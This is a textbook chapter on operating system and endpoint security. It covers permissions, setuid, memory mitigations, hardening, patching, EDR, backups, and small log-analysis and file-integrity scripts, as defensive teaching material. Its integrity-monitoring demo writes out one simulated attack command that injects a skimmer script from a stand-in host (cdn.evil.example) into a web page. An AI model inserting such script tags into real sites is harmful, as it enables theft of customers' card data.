# Chapter 6: Operating system and endpoint security


Sooner or later every attack lands on a computer: a laptop, a server, a phone, a virtual machine. That **endpoint** is where data is decrypted, where passwords are typed and where malware runs. This chapter covers how operating systems protect themselves and their users, how to harden and patch them, and the tools that watch endpoints for attacks. Examples use Linux because it runs most servers and is easy to experiment with; the same ideas apply to Windows and macOS, and the differences are noted along the way.

## 6.1 What the operating system does for security

An operating system is a security system as much as anything else. Its kernel enforces the boundaries that let many programs and many users share one machine:

- **Privilege separation.** The kernel runs in a privileged processor mode; ordinary programs run in user mode and must ask the kernel to touch hardware, files or other processes. A bug in a user program should not be able to take over the machine.
- **Process isolation.** Each process has its own virtual memory, so one program cannot read another’s secrets directly.
- **Users and permissions.** Every process runs as some user, and every file and resource has rules about which users may do what.
- **Auditing.** The system records security-relevant events in logs.

Attacks on endpoints are therefore largely attacks on these boundaries: getting code to run at all (initial execution), then gaining more privileges than you started with (**privilege escalation**), then staying (**persistence**). Defences aim to stop each step and to notice when one happens.

## 6.2 Users, groups and file permissions on Linux

Linux and other Unix-like systems give every file an owner, a group, and three sets of permissions: for the owner (**u**ser), the **g**roup and everyone else (**o**ther). Each set has read (**r**), write (**w**) and execute (**x**) bits, often written as an octal digit where r=4, w=2 and x=1.

```console
$ umask 022; echo "payroll" > payroll.csv
$ ls -l payroll.csv
-rw-r--r-- ... payroll.csv
$ chmod 600 payroll.csv
$ touch deploy.sh; chmod 750 deploy.sh
$ stat -c '%a %A %n' payroll.csv deploy.sh
600 -rw------- payroll.csv
750 -rwxr-x--- deploy.sh
```

The default `umask` of 022 created `payroll.csv` readable by everyone (`644`). `chmod 600` restricted it to its owner. The script is `750`: the owner may read, write and run it, the group may read and run it, and others get nothing. Over-permissive files are a common finding in security reviews: configuration files containing database passwords left world-readable, scripts that any user may edit but that run as root.

The system’s own account files show the same idea at work:

```console
$ ls -l /etc/passwd /etc/shadow
-rw-r--r-- 1 root root   2848 Dec 19 13:57 /etc/passwd
-rw-r----- 1 root shadow 1391 Dec 19 13:57 /etc/shadow
```

`/etc/passwd` lists accounts and must be readable by every program that turns user IDs into names. The password hashes were moved long ago into `/etc/shadow`, readable only by root and the `shadow` group, so that ordinary users cannot copy the hashes and crack them offline.

The all-powerful account is **root** (user ID 0). Logging in as root routinely is a bad idea, because every mistake and every compromised program then has full control. Instead, administrators use **sudo** to run individual commands with elevated rights, which also leaves an audit trail of who did what. Membership of the `sudo` or `wheel` group effectively means administrator access, so it should be kept small.

Two special permission bits deserve attention. A program with the **setuid** bit runs with its owner’s privileges rather than the caller’s, which lets ordinary users run tasks like changing their own password:

```console
$ find /usr/bin /usr/sbin -perm -4000 -type f | sort | head
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
/usr/bin/umount
```

Every one of these is a small door into root, so they are written very carefully. A vulnerable or unexpected setuid program is a classic privilege-escalation route, and an attacker who gains root often creates one as a backdoor. Defenders keep a list of expected setuid files and investigate changes.

Beyond ordinary permissions, Linux offers **mandatory access control** frameworks (Section 5.7), **SELinux** and **AppArmor**, which confine what each program may do even if it runs as root: the web server may read its web directory and nothing else, whoever it runs as. **Capabilities** split root’s powers into pieces, so a program that only needs to open port 443 does not need full root.

## 6.3 Windows and macOS in brief

Windows uses a different model with the same goals. Files and objects carry **access control lists (ACLs)** that grant permissions to users and groups. **User Account Control (UAC)** means even administrators run with standard rights until they approve an elevation prompt. **Windows Defender** antivirus, **SmartScreen** reputation checks, **BitLocker** disk encryption and **Credential Guard**, which isolates stored credentials from the rest of the system using virtualisation, are built in. The **Windows Event Log** records security events by numeric ID; a few every analyst learns early are 4624 (successful logon), 4625 (failed logon), 4688 (new process created) and 4720 (user account created).

macOS combines a Unix permission model with **System Integrity Protection**, which stops even root from modifying core system files; **Gatekeeper** and notarisation, which check that apps come from identified developers and have been scanned by Apple; app **sandboxing**; and **FileVault** disk encryption.

Mobile operating systems went further from the start. iOS and Android sandbox every app, ask the user before granting access to the camera, location or contacts, sign and review apps through official stores, and encrypt storage by default. As a result, mobile malware usually relies on persuading users to install apps from outside the official stores, grant excessive permissions, or hand over credentials through phishing, rather than on breaking the platform.

## 6.4 Memory protections

Many of the most serious vulnerabilities in history have been **memory-safety bugs** in programs written in C and C++: writing past the end of a buffer (a **buffer overflow**), using memory after it has been freed, or reading memory that should be off-limits. A classic stack buffer overflow overwrites the return address of a function so that, when it returns, the processor jumps to code the attacker supplied. Microsoft and Google have each reported that around 70% of the serious security bugs in their large C and C++ codebases were memory-safety issues.

Operating systems and compilers added layers of mitigation, each making exploitation harder:

| Mitigation | What it does | What it stops |
| --- | --- | --- |
| Non-executable memory (NX, DEP) | Marks data areas such as the stack as non-executable | Running injected code directly from data |
| Address space layout randomisation (ASLR) | Places code and data at random addresses each run | Attacks that need to know where things are in memory |
| Stack canaries | Puts a secret value before the return address and checks it before returning | Simple stack overflows that overwrite the return address |
| Control-flow integrity | Checks that jumps and calls go only to valid targets | Hijacking program flow with reused code fragments |
| Memory-safe languages | Rust, Go, Java, C#, Python and others prevent these bugs by design | The whole bug class |

You can check that ASLR is enabled on Linux; `2` means full randomisation:

```console
$ cat /proc/sys/kernel/randomize_va_space
2
```

The long-term fix is the last row. Governments and major vendors now actively encourage new code to be written in memory-safe languages, and projects such as the Linux kernel and Android have begun adopting Rust. The book on how computers work in this library explains memory and buffer overflows from the bottom up in C.

## 6.5 Hardening

A freshly installed system is built to work out of the box for everyone, not to resist attack. **Hardening** reduces its attack surface and tightens its configuration. The core steps are the same on every platform:

1. **Remove or disable what you do not need**: unused services, software, user accounts, browser plugins and network protocols. Every running service is attack surface.
2. **Change defaults**: default passwords, sample applications, default administrator account names.
3. **Apply least privilege**: run services as dedicated low-privilege users; give staff standard accounts, not local administrator rights.
4. **Enable built-in protections**: host firewall (Section 3.7), disk encryption, secure boot, exploit mitigations, application control.
5. **Configure logging** and send logs somewhere the attacker cannot easily erase them.
6. **Patch** (Section 6.6).

You do not need to invent a hardening standard. The **CIS Benchmarks**, published free by the Center for Internet Security, give detailed, consensus-based configuration recommendations for every major operating system, cloud platform, browser and database, and tools exist to check systems against them automatically. Government agencies publish similar guides.

Two hardware features underpin modern endpoint security. **Secure Boot** checks the digital signature of each piece of boot software before running it, so malware cannot insert itself before the operating system loads. A **Trusted Platform Module (TPM)** is a small security chip that stores keys, enables disk encryption that unlocks only on an untampered machine, and can attest to the device’s state, which zero trust systems use to decide whether a device is healthy enough to access company data.

**Application allowlisting** flips the default for software: only approved programs may run, so unknown malware simply fails to execute. It is one of the most effective controls against malware and ransomware, and among the hardest to operate, because every legitimate new program must be approved. Windows provides it through App Control for Business and AppLocker.

## 6.6 Vulnerability and patch management

The 2026 DBIR’s headline finding, that exploiting vulnerabilities is now the leading way into organisations (Chapter 1), makes patching the most important routine job in security. The vocabulary:

- A **CVE** (Common Vulnerabilities and Exposures) identifier, such as CVE-2021-44228 for Log4Shell, gives each publicly known vulnerability a unique name. The programme is run by MITRE with US government funding, and the NIST National Vulnerability Database adds analysis.
- **CVSS** (Common Vulnerability Scoring System) rates severity from 0.0 to 10.0 based on how a flaw is exploited and what it affects. Version 4.0 was published in November 2023. A score measures severity, not the risk to you.
- **EPSS** (Exploit Prediction Scoring System) estimates the probability that a vulnerability will be exploited in the wild in the next 30 days.
- The **CISA Known Exploited Vulnerabilities (KEV) catalog** lists vulnerabilities confirmed to be exploited in real attacks. US federal agencies must fix them by set deadlines, and it is an excellent priority list for everyone else.
- A **zero-day** is a vulnerability that attackers exploit before the vendor has released a fix, giving defenders “zero days” of warning. Most breaches, however, exploit **n-day** vulnerabilities, ones with patches available that the victim had not yet applied.

No organisation can patch everything instantly, so patch management is prioritisation. A sensible order: vulnerabilities in the KEV catalog or with high EPSS scores on internet-facing systems first, within days; other critical and high-severity issues next; the rest on a regular monthly cycle. The process needs an accurate asset inventory (you cannot patch what you do not know about), automated deployment, testing for business-critical systems, and verification that patches actually installed. Systems that can no longer be patched because the vendor has ended support, such as Windows 10 after October 2025 for organisations without extended support, need replacing or isolating with compensating controls.

## 6.7 Endpoint protection: from antivirus to EDR

Traditional **antivirus** compared files against **signatures**, patterns that identify known malware. It is cheap and still useful, but attackers easily change their malware to avoid signatures, and many modern attacks use no malware files at all, abusing legitimate built-in tools such as PowerShell instead (called **living off the land**).

**Endpoint detection and response (EDR)** tools record what happens on each endpoint (processes started, files written, network connections, registry changes, logins), send the data to a central platform, and detect suspicious behaviour, such as a word processor launching a command shell that downloads a file and disables backups. Analysts can then investigate the full chain of events and respond remotely, for instance by isolating the machine from the network with one click. **Extended detection and response (XDR)** combines endpoint data with identity, email, network and cloud data. These tools are central to the security operations work outlined in Chapter 12 and covered fully in the companion book on defensive security.

Two simpler techniques are worth knowing because you can build them yourself. Both run on any Linux machine.

### Reading logs: spotting password guessing

Every internet-facing SSH server is attacked by automated password guessing within minutes of going online. Its authentication log records each attempt. Here is a short sample of the kind of entries you would see in `/var/log/auth.log` on Ubuntu, using documentation-reserved IP addresses:

```text
Dec 22 03:14:07 web1 sshd[2211]: Failed password for root from 203.0.113.45 port 52114 ssh2
Dec 22 03:14:09 web1 sshd[2211]: Failed password for root from 203.0.113.45 port 52114 ssh2
Dec 22 03:14:12 web1 sshd[2213]: Failed password for invalid user admin from 203.0.113.45 port 52130 ssh2
Dec 22 03:14:15 web1 sshd[2215]: Failed password for invalid user test from 203.0.113.45 port 52141 ssh2
Dec 22 03:15:01 web1 CRON[2230]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Dec 22 03:20:44 web1 sshd[2301]: Failed password for invalid user oracle from 198.51.100.7 port 40022 ssh2
Dec 22 03:20:47 web1 sshd[2301]: Failed password for invalid user oracle from 198.51.100.7 port 40022 ssh2
Dec 22 08:02:10 web1 sshd[2650]: Accepted publickey for rosa from 192.168.10.23 port 50110 ssh2: ED25519 SHA256:kV3...
Dec 22 08:05:31 web1 sudo:     rosa : TTY=pts/0 ; PWD=/home/rosa ; USER=root ; COMMAND=/usr/bin/apt upgrade
Dec 22 23:47:52 web1 sshd[3120]: Failed password for tom from 203.0.113.45 port 61002 ssh2
Dec 22 23:47:58 web1 sshd[3120]: Accepted password for tom from 203.0.113.45 port 61002 ssh2
```

This script, saved as `failed_logins.py`, summarises such a log:

```python
"""Summarise SSH logins from a Linux auth log and flag suspicious successes."""
import re
import sys
from collections import Counter

FAILED = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+)")
ACCEPTED = re.compile(r"Accepted (\S+) for (\S+) from (\S+)")

failures, users_tried = Counter(), {}
successes = []
with open(sys.argv[1]) as log:
    for line in log:
        if m := FAILED.search(line):
            user, ip = m.groups()
            failures[ip] += 1
            users_tried.setdefault(ip, set()).add(user)
        elif m := ACCEPTED.search(line):
            successes.append(m.groups())          # (method, user, ip)

print("Failed logins by source:")
for ip, count in failures.most_common():
    print(f"  {ip:15} {count:3} attempts, users tried: {', '.join(sorted(users_tried[ip]))}")

print("Successful logins:")
for method, user, ip in successes:
    flag = "  <-- ALERT: success from an address with failures" if ip in failures else ""
    print(f"  {user:6} via {method:9} from {ip}{flag}")
```

With the sample saved as `auth.log`:

```console
$ python3 failed_logins.py auth.log
Failed logins by source:
  203.0.113.45      5 attempts, users tried: admin, root, test, tom
  198.51.100.7      2 attempts, users tried: oracle
Successful logins:
  rosa   via publickey from 192.168.10.23
  tom    via password  from 203.0.113.45  <-- ALERT: success from an address with failures
```

Read the result as an analyst would. Background noise of failed guesses for `root`, `admin` and `oracle` is normal for any internet-facing server and mostly harmless if passwords are strong. The important line is the last: the same address that was guessing passwords successfully logged in as `tom`, at midnight, with a password. That is a likely compromised account and should trigger an investigation. The fixes are equally clear: disable password logins for SSH entirely (`PasswordAuthentication no` in the SSH server configuration) so only keys work, disable direct root login, restrict SSH to known networks with the firewall, and consider a tool such as fail2ban that blocks addresses after repeated failures. Real security teams do this kind of correlation at scale in a SIEM (Chapter 12).

### File integrity monitoring

Attackers who compromise a web server often modify its files, for example adding a script that skims card numbers from the checkout page, a technique behind many attacks on online shops. **File integrity monitoring (FIM)** detects this by recording a hash of every important file (Section 4.2) and alerting when any changes. A minimal version:

```python
"""A tiny file integrity monitor: record SHA-256 hashes, then report changes."""
import hashlib, json, os, sys

def snapshot(root):
    hashes = {}
    for folder, _, files in os.walk(root):
        for name in files:
            path = os.path.join(folder, name)
            with open(path, "rb") as f:
                hashes[os.path.relpath(path, root)] = hashlib.sha256(f.read()).hexdigest()
    return hashes

command, root, baseline_file = sys.argv[1], sys.argv[2], sys.argv[3]
if command == "baseline":
    with open(baseline_file, "w") as f:
        json.dump(snapshot(root), f, indent=1)
    print("baseline saved")
else:                                             # "check"
    with open(baseline_file) as f:
        old = json.load(f)
    new = snapshot(root)
    for path in sorted(old.keys() | new.keys()):
        if path not in new:
            print("DELETED ", path)
        elif path not in old:
            print("ADDED   ", path)
        elif old[path] != new[path]:
            print("MODIFIED", path)
    print("check complete")
```

Try it on a tiny website, then simulate an attacker’s changes:

```console
$ mkdir site && echo "<h1>Rosa's Bakery</h1>" > site/index.html && echo "body{color:brown}" > site/style.css
$ python3 fim.py baseline site baseline.json
baseline saved
$ echo '<script src="https://cdn.evil.example/skim.js"></script>' >> site/index.html
$ echo '<?php /* file nobody deployed */ ?>' > site/up.php
$ rm site/style.css
$ python3 fim.py check site baseline.json
MODIFIED index.html
DELETED  style.css
ADDED    up.php
check complete
```

All three changes are caught. Production FIM tools add scheduling, alerting, tracking of permissions and owners, and protection of the baseline itself; an attacker who can rewrite `baseline.json` can hide their changes, so real systems store the baseline elsewhere or sign it.

## 6.8 Backups: the last line of defence

When prevention and detection fail, backups decide whether an organisation recovers in hours or loses everything. Ransomware operators know this and hunt for backups to delete or encrypt them first. The traditional **3-2-1 rule** says: keep at least **three** copies of data, on **two** different kinds of storage, with **one** copy off-site. Modern guidance adds two more: one copy **offline or immutable** (it cannot be changed or deleted, even by an administrator, for a set period) and **zero** errors on regularly tested restores, giving 3-2-1-1-0. A backup that has never been restored is a hope, not a plan. Backup systems should use separate credentials from the main network, so that an attacker with domain administrator rights cannot simply log in and delete them.

## 6.9 Worked example: hardening a new Linux web server

A small company is launching a new Ubuntu server to host its website. Following this chapter, the administrator’s checklist:

| Area | Action | Why |
| --- | --- | --- |
| Accounts | Create a personal admin account with sudo; disable direct root login over SSH | Accountability; no shared all-powerful login |
| SSH | Key-based login only (`PasswordAuthentication no`); allow only the admin group; restrict to the office address in the firewall | Removes password guessing entirely, as seen in Section 6.7 |
| Firewall | The default-deny nftables rules from Section 3.7: web ports open, SSH from one subnet | Minimises exposed attack surface |
| Services | List listening ports with `ss -tlnp`; remove anything not needed | Every service is a door |
| Web server | Run as its own unprivileged user; AppArmor profile enforced; TLS 1.2 and 1.3 only with certificates renewed automatically | Least privilege; strong transport security |
| Patching | Enable automatic security updates (`unattended-upgrades`); subscribe to the vendor’s security notices | Closes known vulnerabilities fast |
| Hardening baseline | Run an automated check against the CIS Benchmark for Ubuntu and fix the high-priority findings | A consensus standard instead of guesswork |
| Logging | Forward system and web logs to a central log service; alert on SSH successes from new addresses | Logs that survive a compromise |
| Integrity | Monitor the web root with file integrity monitoring | Detects tampering such as card skimmers |
| Backups | Nightly backups of site and database to separate, immutable storage; test a restore monthly | Recovery from ransomware or mistakes |

None of these steps takes more than an hour, and together they defeat the automated attacks that hit every new server within minutes of going online.

## Exercises

1. Write the octal permission for each: (a) owner read and write only; (b) owner all, group read and execute, others nothing; (c) everyone read only. Which would you use for a file containing an API key?
2. Why were password hashes moved from `/etc/passwd` to `/etc/shadow`? What attack does this prevent?
3. Explain how a setuid program can lead to privilege escalation, and describe a monitoring control that would detect a new setuid backdoor.
4. For each memory protection in Section 6.4, describe in one sentence what an attacker must do to get around it, and why combining them helps.
5. A vulnerability scanner reports 1,200 findings across 300 servers. Describe how you would prioritise using CVSS, EPSS, the KEV catalog and exposure to the internet.
6. Extend `failed_logins.py` to report, for each source address, the time of its first and last attempt, and to flag any address with more than ten failures in a minute.
7. Extend `fim.py` to also detect changes in file permissions, using `os.stat`. Test it by running `chmod 777` on one file.
8. A company’s backups are stored on a network share that every server can write to. Explain why ransomware makes this dangerous and propose a design that satisfies 3-2-1-1-0.

## Key takeaways

- Operating systems enforce privilege separation, isolation, permissions and auditing; endpoint attacks aim to get code running, escalate privileges and persist.
- Use least privilege everywhere: restrictive file permissions, sudo instead of root, standard user accounts, confined services.
- Memory-safety bugs are a major vulnerability class; ASLR, NX and canaries make them harder to exploit, and memory-safe languages remove them.
- Harden systems against published baselines such as the CIS Benchmarks, and use secure boot, TPMs and application allowlisting where possible.
- Prioritise patching by real-world exploitation (KEV, EPSS) and exposure, not just CVSS scores.
- EDR watches behaviour rather than signatures; even simple log analysis and file integrity monitoring catch real attacks.
- Keep offline or immutable backups and test restores; they are the last line of defence against ransomware.
